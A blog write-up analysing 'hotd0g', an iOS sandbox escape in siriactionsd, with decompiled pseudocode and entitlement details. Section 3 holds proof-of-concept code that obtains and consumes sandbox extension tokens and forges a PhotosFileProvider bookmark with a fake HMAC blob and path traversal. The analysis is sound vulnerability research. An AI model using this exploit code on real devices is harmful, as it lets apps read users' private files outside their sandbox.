---
layout: post
title: "Analyzing hotd0g: iOS Sandbox Escape"
date: 2026-12-23 00:00:00 +0900
categories:
  - N-day Analysis
author: Songhyun Bae
tags: [n-day-analysis, ios, sandbox-escape, hotd0g]
short: "hotd0g Sandbox Escape"
---

Hi! I've recently been studying iOS security, and when [hotd0g](https://github.com/lostfnm/hotd0g), an iOS sandbox escape, was published along with a PoC, I decided to analyze it. In this post, I'll briefly walk through my analysis and share what I learned along the way.

I'm still learning iOS security, so I may have gotten some details wrong. If you spot anything, I'd appreciate a correction!

---

## 1. Overview

hotd0g is a sandbox escape in `siriactionsd` that lets an iOS process access files outside its own sandbox without authorization.

`siriactionsd` is a daemon that provides Siri and Shortcuts functionality through an XPC interface. It also has entitlements and sandbox permissions that ordinary apps do not have so it can perform those tasks.

If the daemon fails to check a caller's permissions when handling an XPC request, a less privileged process can use `siriactionsd` to perform operations beyond its own permissions.

The vulnerability disclosed as hotd0g occurs in `resolveBookmarkData:completion:`, a bookmark-processing method in `siriactionsd`. The behavior of File Providers such as `LocalStorage` and `PhotosFileProvider` extends the impact further.

```mermaid
flowchart LR
    subgraph APP["Sandboxed App"]
        A["Standard entitlements<br/>Limited file access"]
    end

    subgraph SIRI["siriactionsd"]
        B["Entitlement<br/>com.apple.fileprovider.fetch-url<br/><br/>Sandbox Extension issuance"]
    end

    subgraph PHOTO["PhotosFileProvider"]
        C["File access exceptions<br/>/Media/ (R/W)<br/>/Containers/ (R/W)"]
    end

    A ~~~ B ~~~ C

    APP -->|"XPC<br/>resolveBookmarkData:completion:"| SIRI
    SIRI -->|"via fileproviderd"| PHOTO
    PHOTO -.->|"Security-Scoped URL"| SIRI
    SIRI -.->|"Sandbox Extension"| APP
```

<br>

## 2. Getting Started

We can extract the vulnerable `siriactionsd` binary from an IPSW for analysis. I used the iOS 27.3 (24C69) firmware for iPhone 11 (iPhone12,1).

With blacktop's [ipsw](https://github.com/blacktop/ipsw?utm_source=chatgpt.com), we can extract just the `siriactionsd` file without downloading the entire IPSW.

```bash
IPSW_URL=$(ipsw download ipsw --device iPhone12,1 --version 27.3 --urls)

ipsw extract --remote --files --pattern '.*siriactionsd.*' \
    --output firmware-27.3 "$IPSW_URL"
```

Decompiling the main part of `siriactionsd` shows the following:

![Analysis screenshot 1](/assets/img/posts/hotd0g/01.webp){: width="1806" height="834" decoding="async" loading="lazy" }

It obtains `VoiceShortcuts.VCDaemon.daemon`, calls `start()`, and then runs the main run loop. In other words, the `siriactionsd` executable serves as an entry point that starts the daemon, while the main functionality lives in the `VoiceShortcuts` framework.

`VoiceShortcuts` is an Apple private framework. To inspect its implementation, we need to analyze the dyld shared cache.

We can extract the dyld shared cache with `ipsw` as well.

```bash
ipsw extract --remote --dyld --dyld-arch arm64e \
    --output firmware-27.3 "$IPSW_URL"
```

Open the extracted `dyld_shared_cache_arm64e` in IDA, then find and load the VoiceShortcuts module.

![Analysis screenshot 2](/assets/img/posts/hotd0g/02.webp){: width="944" height="546" decoding="async" loading="lazy" }

Following the implementation of `VCDaemon.daemon` reveals that it creates a `VCXPCServer` during initialization.

`VCXPCServer` uses `NSXPCListener` to expose a Mach service named `com.apple.siri.VoiceShortcuts.xpc` and receive XPC connections from other processes. Once a connection is accepted, requests are handled through a `VCVoiceShortcutManagerAccessWrapper` object.

![Analysis screenshot 3](/assets/img/posts/hotd0g/03.webp){: width="1518" height="604" decoding="async" loading="lazy" }

![Analysis screenshot 4](/assets/img/posts/hotd0g/04.webp){: width="1560" height="298" decoding="async" loading="lazy" }

The vulnerable `resolveBookmarkData:completion:` method is also implemented in the `VoiceShortcuts` module.

![Analysis screenshot 5](/assets/img/posts/hotd0g/05.webp){: width="1442" height="306" decoding="async" loading="lazy" }

When an XPC connection is accepted, the connection is configured with an XPC interface that includes `resolveBookmarkData:completion:` and the `VCVoiceShortcutManagerAccessWrapper` object that implements it.

The `com.apple.siriactionsd.plist` file used by `launchd` lists the Mach services exposed by `siriactionsd`.

![Analysis screenshot 6](/assets/img/posts/hotd0g/06.webp){: width="1298" height="650" decoding="async" loading="lazy" }

Ten services are configured under `MachServices`, including `com.apple.siri.VoiceShortcuts.xpc`.

Whether an ordinary app can connect to a particular Mach service depends on its sandbox policy and the daemon's connection acceptance logic. Extracting the `container` sandbox profile applied to ordinary apps from the kernelcache and examining its `mach-lookup` policy shows that `com.apple.siri.VoiceShortcuts.xpc` is on the allowlist.

![Analysis screenshot 7](/assets/img/posts/hotd0g/07.webp){: width="1230" height="266" decoding="async" loading="lazy" }

In short, an ordinary app can look up this Mach service under its sandbox policy, and the daemon accepts its connection, so the app can connect to the XPC service without a special entitlement.

<br>

## 3. Vulnerability Analysis

### 3.1. Sandbox Escape

Let's look at the vulnerable `resolveBookmarkData:completion:` method. The following simplified Objective-C pseudocode captures its key behavior based on IDA's decompilation.

```objc
- (void)resolveBookmarkData:(NSData *)bookmarkData
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper,
                                      NSData *refreshedBookmark,
                                      NSError *error))completion
{
    NSError *error = nil;
    BOOL stale = NO;
    NSURL *url = [NSURL URLByResolvingBookmarkData:bookmarkData
                                           options:0
                                     relativeToURL:nil
                               bookmarkDataIsStale:&stale
                                             error:&error];
    if (!url) {
        completion(nil, nil, error);
        return;
    }

    BOOL didStart = [url startAccessingSecurityScopedResource];
    NSFileCoordinator *coordinator = [NSFileCoordinator new];
    
    [coordinator coordinateReadingItemAtURL:url options:0 error:&error
                                 byAccessor:^(NSURL *coordinatedURL) {
        BOOL writable = [coordinatedURL wf_fileIsWritable];
        FPSandboxingURLWrapper *wrapper =
            [FPSandboxingURLWrapper wrapperWithURL:coordinatedURL
                                         readonly:!writable
                                            error:&error];

        NSData *refreshedBookmark = nil;
        if (stale) {
            refreshedBookmark = [coordinatedURL bookmarkDataWithOptions:0
                                          includingResourceValuesForKeys:nil
                                                           relativeToURL:nil
                                                                   error:&error];
        }
        if (didStart) [url stopAccessingSecurityScopedResource];
        completion(wrapper, refreshedBookmark, error);
    }];
}
```

The overall flow is straightforward. It resolves the supplied bookmark data to a URL, creates an `FPSandboxingURLWrapper` for that URL, and returns the wrapper to the caller.

The problem is that it never separately checks whether the caller is authorized to use this functionality.

The bookmark data is resolved to a URL using `URLByResolvingBookmarkData:options:relativeToURL:bookmarkDataIsStale:error:`. An ordinary bookmark without a security scope can also resolve to a URL here.

Successfully resolving a URL and actually obtaining permission to access the file are separate things.

```objc
NSURL *url = [NSURL URLByResolvingBookmarkData:bookmarkData
                                       options:0
                                 relativeToURL:nil
                           bookmarkDataIsStale:&stale
                                         error:&error];
```

Next, the method calls `startAccessingSecurityScopedResource` to activate any security scope attached to the URL. It returns `true` on success and `false` on failure.

```objc
BOOL didStart = [url startAccessingSecurityScopedResource];
```

Processing continues even when it returns `false`. Thus, an ordinary app can supply a bookmark without a security scope and still reach the subsequent logic.

The method then creates an `NSFileCoordinator` and calls `coordinateReadingItemAtURL:options:error:byAccessor:`. `NSFileCoordinator` coordinates access when multiple processes work with the same file.

Inside the accessor block, it calls `wf_fileIsWritable` on the coordinated URL and creates an `FPSandboxingURLWrapper` based on the result.

```objc
NSFileCoordinator *coordinator = [NSFileCoordinator new];

[coordinator coordinateReadingItemAtURL:url options:0 error:&error
                             byAccessor:^(NSURL *coordinatedURL) {
    BOOL writable = [coordinatedURL wf_fileIsWritable];
    FPSandboxingURLWrapper *wrapper =
        [FPSandboxingURLWrapper wrapperWithURL:coordinatedURL
                                     readonly:!writable
                                        error:&error];

    NSData *refreshedBookmark = nil;
    if (stale) {
        refreshedBookmark = [coordinatedURL bookmarkDataWithOptions:0
                                      includingResourceValuesForKeys:nil
                                                       relativeToURL:nil
                                                               error:&error];
    }
    if (didStart) [url stopAccessingSecurityScopedResource];
    completion(wrapper, refreshedBookmark, error);
}];
```

The important part here is `FPSandboxingURLWrapper`.

On iOS, a sandbox extension can grant additional access to a resource that the sandbox would otherwise restrict. A sandbox extension is a token used to grant access to a particular resource dynamically.

`FPSandboxingURLWrapper` carries both a URL and access rights for it. Internally, it requests a sandbox extension. Whether that extension can be issued depends on the issuing process's sandbox policy and effective permissions.

If `siriactionsd` successfully issues an extension for the path and token class and returns the wrapper, an ordinary app can consume the token and access that path.

Looking at `siriactionsd`'s sandbox profile and entitlements confirms that it can access a broader range of files than an ordinary app. For example, it has read access to `/Library/Caches/com.apple.Pasteboard/` and a corresponding rule for issuing read-only sandbox extensions.

```xml
<key>com.apple.security.exception.files.home-relative-path.read-only</key>
<array>
    <string>/Library/Caches/com.apple.Pasteboard/</string>
    <string>/Library/Shortcuts/QuarantineAsset/</string>
</array>
```

```scheme
(allow file-issue-extension
    (require-all
        (extension-class "com.apple.app-sandbox.read")
        (extension "com.apple.security.exception.files.home-relative-path.read-only")
    )
)
```

To test this, I wrote a small PoC that passes a bookmark for `/Library/Caches/com.apple.Pasteboard/` from an ordinary app to `siriactionsd` and compares file access before and after consuming the returned token. Here is the core code.

```objc
NSString *path = @"/private/var/mobile/Library/Caches/com.apple.Pasteboard";

// 1. Before the request: check whether the ordinary app can open it
int fd = open(path.fileSystemRepresentation, O_RDONLY);
int beforeErrno = fd >= 0 ? 0 : errno;
if (fd >= 0) close(fd);

// 2. Create an ordinary bookmark without security scope options
NSError *bookmarkError = nil;
NSData *bookmark = [[NSURL fileURLWithPath:path]
    bookmarkDataWithOptions:0
    includingResourceValuesForKeys:nil
    relativeToURL:nil
    error:&bookmarkError];

// 3. Pass the bookmark to siriactionsd and receive the wrapper's token
__block NSData *token = nil;
dispatch_semaphore_t done = dispatch_semaphore_create(0);

[gProxy resolveBookmarkData:bookmark
                 completion:^(FPSandboxingURLWrapper *wrapper,
                              NSData *updatedBookmark,
                              NSError *error) {
    if (wrapper) token = [(id)wrapper valueForKey:@"scope"];
    dispatch_semaphore_signal(done);
}];

dispatch_semaphore_wait(done, dispatch_time(DISPATCH_TIME_NOW,
                                            8 * NSEC_PER_SEC));

// 4. Consume the returned sandbox extension in the app
NSMutableData *terminated = [token mutableCopy];
char zero = 0;
[terminated appendBytes:&zero length:1];
int64_t handle = sandbox_extension_consume(terminated.bytes);

// 5. Open the same path again to check for a change in access
fd = open(path.fileSystemRepresentation, O_RDONLY);
int afterErrno = fd >= 0 ? 0 : errno;
if (fd >= 0) close(fd);

NSLog(@"before=%d, token=%lu bytes, handle=%lld, after=%d",
      beforeErrno, (unsigned long)token.length, handle, afterErrno);

```

Here is the PoC running on a non-jailbroken iPhone 15 with iOS 27.2.1. The app could open the path after receiving the sandbox extension, although the sandbox had blocked access beforehand.

<figure class="image-pair" aria-label="Comparison of ordinary bookmark PoC results">
  <img src="{{ '/assets/img/posts/hotd0g/09.webp' | relative_url }}" alt="File access blocked before running the ordinary bookmark PoC" width="1179" height="2556" decoding="async" loading="lazy">
  <img src="{{ '/assets/img/posts/hotd0g/08.webp' | relative_url }}" alt="File access succeeds after running the ordinary bookmark PoC" width="1179" height="2556" decoding="async" loading="lazy">
</figure>

### 3.2. Extending the Impact

The approach above is limited by what `siriactionsd` itself can access. hotd0g uses a File Provider to extend that range.

First, `siriactionsd` has an unusual entitlement named `com.apple.fileprovider.fetch-url`.

```xml
<key>com.apple.fileprovider.fetch-url</key>
<true/>
```

File Provider lets other apps use files and directories managed by a file provider. It is part of what enables access to iCloud Drive and other storage providers through the iOS Files app.

Ordinary apps can also access files managed by a File Provider through public APIs such as the document picker. The `com.apple.fileprovider.fetch-url` entitlement is therefore not always required to use File Provider. In this analysis, I found that it plays a role in validating the blob contained in a File Provider identifier. I'll explain this in more detail below.

Also, the bookmarks discussed earlier can contain information about File Provider items as well as ordinary files. When such a bookmark is resolved, the File Provider participates in obtaining the item's actual URL.

File Provider extensions run as separate processes, each with its own sandbox profile and entitlements.

For example, `PhotosFileProvider` has the following file access exceptions in its entitlements.

```xml
<key>com.apple.security.exception.files.home-relative-path.read-write</key>
<array>
    <string>/Containers/</string>
    <string>/Media/</string>
</array>
```

These exceptions give `PhotosFileProvider` read and write access to a wider range of files than an ordinary app.

When `PhotosFileProvider` returns an item's URL, `FPXExtensionContext` on the provider side creates an `FPSandboxingURLWrapper` for it. This requests a sandbox extension for the URL, and the resulting wrapper is sent in the XPC response.

The receiving side calls `assembleURL:sandbox:physicalURL:physicalSandbox:` while deserializing the wrapper. The following pseudocode shows just the part that attaches the received scope to the URL.

```objc
+ (NSURL *)assembleURL:(NSURL *)url
               sandbox:(NSData *)sandbox
           physicalURL:(NSURL *)physicalURL
       physicalSandbox:(NSData *)physicalSandbox
{
    if (url && sandbox)
        __CFURLAttachSecurityScopeToFileURL(url, sandbox);

    if (physicalURL && physicalSandbox)
        __CFURLAttachSecurityScopeToFileURL(physicalURL, physicalSandbox);

    // Other processing, including attaching physicalURL, omitted
    return url;
}
```

The security scope supplied by the File Provider is now attached to the URL. When `siriactionsd` subsequently calls `startAccessingSecurityScopedResource`, it can use that scope.

Thus, resolving a bookmark through `PhotosFileProvider` can produce a security-scoped URL with an attached sandbox extension.

Now let's return to `resolveBookmarkData:completion:`.

```objc
BOOL didStart = [url startAccessingSecurityScopedResource];
```

Unlike the ordinary bookmark above, this URL has a security scope supplied by the File Provider.

`siriactionsd` can therefore use the sandbox extension supplied by the File Provider and carry out the subsequent steps with the additional access it grants. It can then issue a sandbox extension for a path where issuance had previously failed and return that extension to the ordinary app inside an `FPSandboxingURLWrapper`.

Another interesting detail I found while analyzing File Provider bookmarks was how the blob is validated.

The blob in the File Provider identifier I analyzed contains HMAC-SHA256 authentication data. An HMAC uses a secret key to authenticate the integrity and origin of a message.

```txt
fp:/<blob>/<provider>/<domain>/<item>
fp:/<base64 HMAC>/com.apple.CloudDocs.iCloudDriveFileProvider/<domain UUID>/__fp/fs/fileID(58147)
```

However, `fileproviderd` uses a different validation path depending on the caller's entitlement. This pseudocode summarizes the relevant logic from IDA's decompilation.

```objc
BOOL canFetchURL =
    [xpcConnection hasEntitlement:@"com.apple.fileprovider.fetch-url"];

if (!canFetchURL && !consumerIdentifier) {
    completion(nil, FPNotPermittedError());
    return;
}

FPItemID *itemID;
if (canFetchURL) {
    itemID = [accessControlStore
        parseUnverifiedBookmark:bookmarkableString];
} else {
    itemID = [accessControlStore
        verifyBookmark:bookmarkableString
            auditToken:callerAuditToken
    consumerIdentifier:consumerIdentifier];
}
```

This is where `com.apple.fileprovider.fetch-url` comes into play. In the call path I analyzed, the entitlement causes `parseUnverifiedBookmark:` to be used instead of the normal HMAC verification.

Ultimately, the difference between the original caller's permissions and those of the process handling the request expands the impact of the vulnerability.

To test this, I wrote a small PoC comparing file access through `PhotosFileProvider` with access through an ordinary bookmark. Here is the core code.

```objc
NSString *path = @"/private/var/mobile/Media";

// 1. Ordinary bookmark: check whether it grants access
NSDictionary *direct = hd_grant_unchecked(path);
int fd = open(path.fileSystemRepresentation, O_RDONLY);
int afterRegular = fd >= 0 ? 0 : errno;
if (fd >= 0) close(fd);

// 2. Replace the PhotosFileProvider identifier's blob with another 32-byte value
NSData *carrier = nil;
NSString *originalBlob = nil;
FPCarrier(&carrier, &originalBlob, NULL);

uint8_t bytes[32];
memset(bytes, 0x04, sizeof(bytes));
NSString *alternateBlob = [[NSData dataWithBytes:bytes length:sizeof(bytes)]
    base64EncodedStringWithOptions:0];

NSString *fpID = FPIDMake(alternateBlob,
    @"com.apple.mobileslideshow.PhotosFileProvider",
    @"",
    @"../../../../../Media");

NSString *rebuildError = nil;
NSData *forged = RebuildWithKey(carrier, 0x2070,
    [fpID dataUsingEncoding:NSUTF8StringEncoding],
    0x0101, NO, &rebuildError);

// 3. Pass the modified bookmark over XPC and consume the returned token
NSDictionary *photos = ReplyShapeResolve(forged, @"photos");

fd = open(path.fileSystemRepresentation, O_RDONLY);
int afterPhotos = fd >= 0 ? 0 : errno;
if (fd >= 0) close(fd);

NSLog(@"regular=%d (%@), photos=%d (%@, %@ B)",
      afterRegular, direct[@"stage"],
      afterPhotos, photos[@"state"], photos[@"tokenBytes"]);
```

Here is the PoC running on a non-jailbroken iPhone 15 with iOS 27.2.1. The app could open a directory through the File Provider path that it could not access with an ordinary bookmark.

<figure class="image-pair" aria-label="Comparison of PhotosFileProvider PoC results">
  <img src="{{ '/assets/img/posts/hotd0g/10.webp' | relative_url }}" alt="File access blocked before running the PhotosFileProvider PoC" width="1179" height="2556" decoding="async" loading="lazy">
  <img src="{{ '/assets/img/posts/hotd0g/11.webp' | relative_url }}" alt="File access succeeds after running the PhotosFileProvider PoC" width="1179" height="2556" decoding="async" loading="lazy">
</figure>

The public hotd0g README also describes extending the impact through `LocalStorage`. I do not reproduce that approach in this post.

<br>

## 4. Conclusion

The hotd0g README also discusses `resolveFilePath:workflowID:completion:`, which provides similar functionality.

That method checks the caller's permissions through `VCAccessSpecifier`'s `allowFileBookmarksAccess`, then fetches and processes a bookmark stored in `WFDatabase`. By contrast, the `resolveBookmarkData:completion:` method examined above omits that permission check.

```objc
- (void)resolveFilePath:(NSString *)path
             workflowID:(NSString *)workflowID
             completion:(void (^)(FPSandboxingURLWrapper *, NSError *))completion
{
    if (![self.accessSpecifier allowFileBookmarksAccess]) {
        completion(nil, [NSError vc_voiceShortcutErrorWithCode:1011 reason:@"Access was denied"]);
        return;
    }

    NSError *error = nil;
    NSData *bookmark = [[WFDatabase defaultDatabase]
                          bookmarkDataForWorkflowID:workflowID
                                               path:[path stringByStandardizingPath]
                                              error:&error];
    if (!bookmark) { completion(nil, error); return; }

    BOOL stale = NO;
    NSURL *url = [NSURL URLByResolvingBookmarkData:bookmark.bookmarkData
                                           options:0
                                     relativeToURL:nil
                               bookmarkDataIsStale:&stale
                                             error:&error];
    if (!url) { completion(nil, error); return; }

    [url startAccessingSecurityScopedResource];
    NSFileCoordinator *coordinator = [NSFileCoordinator new];
    [coordinator coordinateReadingItemAtURL:url options:0 error:&error byAccessor:^(NSURL *u) {
        BOOL writable = [u wf_fileIsWritable];
        FPSandboxingURLWrapper *wrapper =
            [FPSandboxingURLWrapper wrapperWithURL:u readonly:!writable error:&error];
        completion(wrapper, error);
    }];
}
```

It therefore seems that `resolveBookmarkData:completion:` also needs to validate the caller's permissions.

Recently, people have been chaining this sandbox escape with other vulnerabilities and developing various tweaks that use it. I'd like to analyze some of those examples when I have time.

I was also curious where the name hotd0g came from, but apparently it doesn't have a particular meaning. 😬

![Analysis screenshot 12](/assets/img/posts/hotd0g/12.webp){: width="1945" height="334" decoding="async" loading="lazy" }

<br>

## 5. References

- [hotd0g — Source code and README](https://github.com/lostfnm/hotd0g)
- [NSURL — Apple Developer Documentation](https://developer.apple.com/documentation/foundation/nsurl?language=objc)
- [About Files and Directories](https://developer.apple.com/library/archive/documentation/FileManagement/Conceptual/FileSystemProgrammingGuide/Introduction/Introduction.html#//apple_ref/doc/uid/TP40010672-CH1-SW1)
- [URLByResolvingBookmarkData — Apple Developer Documentation](https://developer.apple.com/documentation/foundation/nsurl/urlbyresolvingbookmarkdata:options:relativetourl:bookmarkdataisstale:error:)
- [startAccessingSecurityScopedResource() — Apple Developer Documentation](<https://developer.apple.com/documentation/foundation/nsurl/startaccessingsecurityscopedresource()>)

---
